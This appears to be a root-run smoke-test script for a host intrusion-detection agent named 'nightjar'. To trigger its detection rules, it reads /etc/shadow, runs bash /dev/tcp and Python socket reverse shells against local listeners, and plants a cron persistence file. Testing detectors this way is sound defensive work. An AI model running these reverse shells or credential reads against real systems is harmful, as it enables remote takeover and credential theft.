#!/usr/bin/env bash
# Quick host-level smoke test: start the agent, do a few suspicious things,
# print the alerts. Needs root. Run from the repo root.
set -u
OUT=${OUT:-/tmp/nightjar-smoke}
mkdir -p "$OUT"
rm -f "$OUT"/alerts.jsonl "$OUT"/ready
./bin/nightjar run -rules rules -alerts "$OUT/alerts.jsonl" -stats "$OUT/stats.json" \
  -duration "${DURATION:-25s}" -ready-file "$OUT/ready" -no-color 2>"$OUT/agent.log" &
AGENT=$!
for _ in $(seq 100); do [ -f "$OUT/ready" ] && break; sleep 0.1; done
[ -f "$OUT/ready" ] || { echo "agent did not start"; cat "$OUT/agent.log"; exit 1; }

echo "[*] read /etc/shadow"
cat /etc/shadow >/dev/null

echo "[*] bash /dev/tcp reverse shell"
(timeout 4 nc -l 127.0.0.1 4445 </dev/null >/dev/null &)
sleep 0.3
timeout 2 bash -c 'bash -i >& /dev/tcp/127.0.0.1/4445 0>&1' 2>/dev/null

echo "[*] python reverse shell"
(timeout 4 nc -l 127.0.0.1 4446 </dev/null >/dev/null &)
sleep 0.3
timeout 2 python3 -c 'import socket,os,subprocess
s=socket.socket(); s.connect(("127.0.0.1",4446))
[os.dup2(s.fileno(),f) for f in (0,1,2)]
subprocess.call(["/bin/sh","-i"])' 2>/dev/null

echo "[*] cron persistence"
echo "* * * * * root true" > /etc/cron.d/nightjar-smoke && rm -f /etc/cron.d/nightjar-smoke

wait $AGENT
echo "---- agent log"; cat "$OUT/agent.log"
echo "---- alerts"; jq -c '{rule_id, severity, message}' "$OUT/alerts.jsonl"
